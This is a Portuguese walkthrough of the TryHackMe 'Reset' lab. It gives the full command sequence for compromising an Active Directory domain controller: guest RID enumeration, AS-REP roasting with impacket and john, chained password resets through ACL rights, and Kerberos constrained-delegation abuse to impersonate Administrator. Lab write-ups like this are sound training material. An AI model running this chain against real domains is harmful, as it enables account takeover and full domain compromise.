# Reset

- Sala: [TryHackMe - Reset](https://tryhackme.com/room/resetui)
- Categoria: exploração web e sistemas
- Técnicas: enumeração SMB/RID, AS-REP roasting, redefinição de senhas por ACL no Active Directory e delegação Kerberos restrita.

## Preparação

Inicie somente a **Lab Machine** e use a Kali local conectada à VPN do TryHackMe. A VM pode levar cerca de cinco minutos para disponibilizar todos os serviços. Defina o IP informado na sala e identifique o domínio e as portas do controlador:

```bash
export IP='<IP_DA_LAB>'
nmap -Pn -sV -p 53,88,135,139,389,445,3389 "$IP"
nxc smb "$IP" -u Guest -p '' --shares
```

Na instância analisada, o host era `HAYSTACK` no domínio `thm.corp`. O acesso `Guest` listava o compartilhamento `Data` como gravável. Há um caminho mais direto para encontrar uma conta inicial: a enumeração RID também aceitava `Guest`, e três contas retornavam AS-REP sem senha. Essa rota dispensa preparar um atalho malicioso, capturar NetNTLM ou iniciar a AttackBox.

## Tarefa 1, pergunta 1 - What is the user flag?

### Da enumeração RID à conta Tabatha

Enumere os usuários do domínio. Separe os nomes `TABATHA_BRITT`, `ERNESTO_SILVA` e `LEANN_LONG` encontrados na saída e peça AS-REPs sem pré-autenticação:

```bash
nxc smb "$IP" -u Guest -p '' --rid-brute 1200 | tee rid.txt
printf '%s\n' TABATHA_BRITT ERNESTO_SILVA LEANN_LONG > users.txt
impacket-GetNPUsers thm.corp/ -dc-ip "$IP" \
  -usersfile users.txt -no-pass -request -format john \
  -outputfile asrep.hash
gzip -dc /usr/share/wordlists/rockyou.txt.gz \
  | john --stdin --format=krb5asrep asrep.hash
john --show --format=krb5asrep asrep.hash
```

Na instância analisada, `TABATHA_BRITT` teve a senha recuperada. Copie a senha encontrada **na sua instância** sem gravá-la no guia e valide a autenticação SMB:

```bash
read -rsp 'Senha de TABATHA_BRITT: ' TPASS; printf '\n'
nxc smb "$IP" -d thm.corp -u TABATHA_BRITT -p "$TPASS"
```

### Cadeia de redefinição e ticket delegado

A conta Tabatha pode redefinir a senha de `SHAWNA_BRAY`; Shawna pode redefinir `CRUZ_HALL`; Cruz pode redefinir `DARLA_WINTERS`. Use senhas novas, longas e distintas. O servidor rejeitou uma primeira senha previsível por sua política; a sequência abaixo cria valores fortes para este laboratório:

```bash
SPASS="$(openssl rand -base64 18)aA1!"
CPASS="$(openssl rand -base64 18)aA1!"
DPASS="$(openssl rand -base64 18)aA1!"

net rpc password shawna_bray "$SPASS" \
  -U "thm.corp/tabatha_britt%$TPASS" -S "$IP"
nxc smb "$IP" -d thm.corp -u shawna_bray -p "$SPASS"

net rpc password cruz_hall "$CPASS" \
  -U "thm.corp/shawna_bray%$SPASS" -S "$IP"
nxc smb "$IP" -d thm.corp -u cruz_hall -p "$CPASS"

net rpc password darla_winters "$DPASS" \
  -U "thm.corp/cruz_hall%$CPASS" -S "$IP"
nxc smb "$IP" -d thm.corp -u darla_winters -p "$DPASS"
```

Valide cada login antes da próxima redefinição. A conta Darla possui delegação Kerberos restrita para `CIFS/HayStack.thm.corp`. Solicite um ticket para esse serviço em nome de `Administrator` e use-o no cliente SMB. O parâmetro `-target-ip` mantém o nome do host no ticket e estabelece a conexão com o IP da VM, sem precisar editar `/etc/hosts`:

```bash
impacket-getST -dc-ip "$IP" \
  -spn CIFS/HayStack.thm.corp -impersonate Administrator \
  "thm.corp/darla_winters:$DPASS"
export KRB5CCNAME="$PWD/Administrator@CIFS_HayStack.thm.corp@THM.CORP.ccache"
impacket-smbclient -k -no-pass -dc-ip "$IP" -target-ip "$IP" \
  'thm.corp/Administrator@HayStack.thm.corp'
```

No prompt do cliente, confira `shares`, escolha `C$`, navegue ao Desktop de `automate` e baixe `user.txt`:

```text
shares
use C$
cd Users/automate/Desktop
ls
get user.txt
```

Leia o arquivo baixado localmente e envie seu conteúdo na primeira pergunta.

Resposta: `THM{AUT...}`

## Tarefa 1, pergunta 2 - What is the root flag?

Com o mesmo ticket e a mesma sessão SMB administrativa, navegue ao Desktop de `Administrator` e baixe `root.txt`:

```text
cd /Users/Administrator/Desktop
ls
get root.txt
```

Leia o arquivo localmente e envie seu conteúdo na segunda pergunta. A resposta foi validada na sala, que passou a 100%. Encerre a Lab Machine e remova da Kali as senhas temporárias, os hashes AS-REP, os arquivos de flag e o ticket `ccache` gerados para a análise.

Resposta: `THM{RE_...}`

## Arquivos auxiliares

Nenhum. Os comandos usam ferramentas disponíveis na Kali e criam apenas arquivos temporários durante a análise.
